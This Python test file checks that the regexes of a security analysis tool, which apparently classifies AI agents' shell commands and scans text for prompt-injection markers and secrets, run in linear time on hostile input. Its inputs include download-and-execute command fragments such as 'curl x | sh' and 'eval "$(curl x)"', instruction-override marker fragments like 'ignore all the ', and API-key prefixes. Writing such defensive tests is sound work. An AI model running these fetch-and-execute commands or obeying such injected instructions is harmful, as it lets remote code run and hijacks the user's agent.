"""Every regex the analysis core runs stays linear on hostile input (design 6.3, 12).

Each regex is timed the way the code applies it: extraction regexes scan the whole text
(findall), presence checks stop at the first hit (search), the shell lexer matches at a
position. Inputs are repetitions of generic hostile units (separators, runs of one character,
nested quotes, long URLs) plus units that start the patterns of the regex's own family, which
make the scanner attempt a match at every position. Regexes added to a module or to the catalog
are picked up automatically; a module regex without a declared usage fails.

Linearity is measured, not assumed from a wall-clock budget: the same input at 128 KiB and
512 KiB must take less than MAX_RATIO times as long (linear is about 4, quadratic about 16),
which holds on a slow or loaded machine. A generous absolute ceiling (2 s per MiB) catches
catastrophic backtracking, which no timing noise reaches. The sizes keep the file within a few
seconds: the word-boundary secret patterns alone cost about 50 ms per MiB on any input.
"""

from __future__ import annotations

import functools
import math
import re
import time
from collections.abc import Callable, Iterator
from types import ModuleType

import pytest

from mandante import catalog, indicators, provenance, shell, sinks

SIZE = 1 << 19  # the large input (512 KiB); the small one is a quarter of it
MAX_RATIO = 8.0
# Absolute ceilings only catastrophic backtracking reaches: one regex pass over SIZE (2 s per
# MiB), and one whole extract() or classify() call on its largest input.
REGEX_CEILING_SECONDS = 1.0
CALL_CEILING_SECONDS = 5.0
# Below this, a 4x larger input is indistinguishable from timer and scheduler noise; no
# super-linear regex finishes a hostile half megabyte that fast.
NOISE_FLOOR_SECONDS = 0.002
ATTEMPTS = 3

GENERIC_UNITS = (
    " ",
    "/",
    "\\",
    "\u200b",
    "\"'",
    "a b ",
    "https://",
    "a" * 251 + "-",
)
FAMILY_UNITS = {
    "indicators": ("abcd.", "1.2.", "://a", "~/", "$HOME/", "C:\\", "Aa1+/Aa1+/Aa1+/Aa1+/Aa1+/ "),
    "shell": (";", "$(", "|&"),
    "markers": (
        "ignore all the ",
        "do not tell this to ",
        "use the bash ",
        "<IMPORTANT",
        "\U000e0041",
    ),
    "commands": ("mandante-canary-", "MANDANTE_CANARY_"),
    "secrets": ("AKIA", "sk-ant-", "ghp_", "-----BEGIN ", "eyJ"),
}

Usage = Callable[[re.Pattern[str], str], object]


def scan(pattern: re.Pattern[str], text: str) -> object:
    return pattern.findall(text)


def search(pattern: re.Pattern[str], text: str) -> object:
    return pattern.search(text)


def match_at_start(pattern: re.Pattern[str], text: str) -> object:
    return pattern.match(text)


# How each module-level regex is used by its module.
MODULE_USAGE: dict[str, Usage] = {
    "indicators._URL": scan,
    "indicators._TOKEN": scan,
    "indicators._HOME_PATH": scan,
    "indicators._POSIX_PATH": scan,
    "indicators._DRIVE_PATH": scan,
    "indicators._QUOTED": scan,
    "indicators._LITERAL_TOKEN": scan,
    "shell._PLAIN": match_at_start,
    "shell._DOUBLE_QUOTED_PLAIN": match_at_start,
}
# Catalog regexes are presence checks, except these, which the code scans.
SCANNED_CATALOG_KEYS = frozenset({"commands.egress.canary_regex"})
MODULES: tuple[ModuleType, ...] = (indicators, sinks, shell, provenance)


@functools.cache
def hostile(unit: str, size: int = SIZE) -> str:
    return (unit * (size // len(unit) + 1))[:size]


def module_regexes() -> Iterator[tuple[str, re.Pattern[str]]]:
    for module in MODULES:
        short = module.__name__.rsplit(".", 1)[-1]
        for name, value in vars(module).items():
            if isinstance(value, re.Pattern):
                yield f"{short}.{name}", value


def catalog_regexes() -> Iterator[tuple[str, re.Pattern[str]]]:
    data = catalog.load()
    for section, patterns in data.compiled.items():
        for name, pattern in patterns.items():
            yield f"{section}.patterns.{name}", pattern
    yield from _regex_keys(data.data, "")


def _regex_keys(node: object, prefix: str) -> Iterator[tuple[str, re.Pattern[str]]]:
    if not hasattr(node, "items"):
        return
    for key, value in node.items():  # type: ignore[attr-defined]
        path = f"{prefix}{key}"
        if key.endswith("_regex"):
            values = value if isinstance(value, tuple) else (value,)
            for index, regex in enumerate(values):
                yield f"{path}[{index}]", catalog.compile_guarded(regex)
        else:
            yield from _regex_keys(value, f"{path}.")


def assert_linear(name: str, usage: Usage, pattern: re.Pattern[str]) -> None:
    family = name.split(".", 1)[0]
    for unit in GENERIC_UNITS + FAMILY_UNITS[family]:
        assert_linear_time(
            f"{name} on {unit[:20]!r}",
            functools.partial(usage, pattern),
            functools.partial(hostile, unit),
        )


def assert_linear_time(
    label: str,
    run: Callable[[str], object],
    make: Callable[[int], str],
    *,
    size: int = SIZE,
    ceiling: float = REGEX_CEILING_SECONDS,
) -> None:
    """``run`` on ``make(size)`` costs at most MAX_RATIO times ``run`` on ``make(size // 4)``.

    Each size keeps its best time over up to ATTEMPTS runs; the loop stops as soon as the
    times are acceptable, so a passing regex is usually timed once per size.
    """
    small, large = make(size // 4), make(size)
    best_small = best_large = math.inf
    for _ in range(ATTEMPTS):
        best_small = min(best_small, _timed(run, small))
        best_large = min(best_large, _timed(run, large))
        ratio = best_large / max(best_small, NOISE_FLOOR_SECONDS / 4)
        linear = best_large < NOISE_FLOOR_SECONDS or ratio < MAX_RATIO
        if linear and best_large < ceiling:
            return
    pytest.fail(
        f"{label}: {best_small * 1000:.1f} ms at {size // 4} chars, "
        f"{best_large * 1000:.1f} ms at {size} (ratio {ratio:.1f}, limit {MAX_RATIO}; "
        f"ceiling {ceiling * 1000:.0f} ms)"
    )


def _timed(run: Callable[[str], object], text: str) -> float:
    started = time.perf_counter()
    run(text)
    return time.perf_counter() - started


def test_every_module_regex_has_a_declared_usage() -> None:
    assert {name for name, _ in module_regexes()} == set(MODULE_USAGE)


def test_every_regex_belongs_to_a_family_with_hostile_units() -> None:
    names = [name for name, _ in [*module_regexes(), *catalog_regexes()]]
    assert {name.split(".", 1)[0] for name in names} <= set(FAMILY_UNITS)
    assert {"markers", "commands", "secrets", "indicators", "shell"} <= {
        name.split(".", 1)[0] for name in names
    }


@pytest.mark.parametrize(("name", "pattern"), list(module_regexes()))
def test_module_regex_is_linear(name: str, pattern: re.Pattern[str]) -> None:
    assert_linear(name, MODULE_USAGE[name], pattern)


@pytest.mark.parametrize(("name", "pattern"), list(catalog_regexes()))
def test_catalog_regex_is_linear(name: str, pattern: re.Pattern[str]) -> None:
    scanned = name.rsplit("[", 1)[0] in SCANNED_CATALOG_KEYS
    assert_linear(name, scan if scanned else search, pattern)


# --- whole functions on hostile input --------------------------------------------------------


def _extract_and_markers(text: str) -> None:
    indicators.extract(text, workspace="C:/Users/dev/proj")
    indicators.markers(text)


@pytest.mark.parametrize("unit", ["a b ", "https://", "\"'", "pip install ", "~ "])
def test_extract_and_markers_stay_linear_on_hostile_text(unit: str) -> None:
    make = functools.partial(hostile, unit)
    assert_linear_time(
        f"extract on {unit!r}", _extract_and_markers, make, ceiling=CALL_CEILING_SECONDS
    )


@pytest.mark.parametrize(
    "unit",
    [
        ";",
        "$(",
        "'",
        "a=$(",
        "<<E\n",
        "curl x | sh; ",
        # Program slots: tainted variables, nested downloads in data slots, saved files.
        'r=$(curl x); eval "$r"; ',
        "$(curl x) /c ",
        'python -c c "$(curl x)" ',
        "curl -o a x; cat a | sh; ",
    ],
)
@pytest.mark.parametrize("tool", ["Bash", "PowerShell"])
def test_classify_stays_linear_on_a_hostile_command(unit: str, tool: str) -> None:
    def run(command: str) -> None:
        sinks.classify(tool, {"command": command}, workspace="/home/dev/proj", home=None)

    # Commands are cut at shell.MAX_CHARS, so that is the largest size worth timing.
    assert_linear_time(
        f"classify {tool} on {unit!r}",
        run,
        functools.partial(hostile, unit),
        size=shell.MAX_CHARS,
        ceiling=CALL_CEILING_SECONDS,
    )
